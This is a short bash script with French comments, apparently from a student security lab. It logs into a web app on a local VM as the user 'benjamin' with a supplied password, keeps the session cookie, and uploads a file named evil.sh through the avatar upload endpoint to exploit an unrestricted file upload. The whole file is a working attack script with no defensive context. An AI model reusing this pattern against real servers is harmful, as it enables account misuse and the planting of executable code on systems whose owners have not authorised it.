#Se connecter avec le mdp de Benjamin

if [ "$#" -ne 1 ]; then
    echo "usage: bash script.sh <mdp>" >&2
    exit 1
fi

#Se connecte sur la session de benjamin en recuperant son token de connection place dans le fichier cookies
curl -c cookies.txt -i -X POST http://192.168.56.101:4942/login --data-urlencode "identity=benjamin@student.42.tech" --data-urlencode "password=$1"

#Fait la requete pour changer d'avatar et en envoie un script a la place
curl -i -X POST -b cookies.txt -F file=@evil.sh http://192.168.56.101:4942/upload/avatar
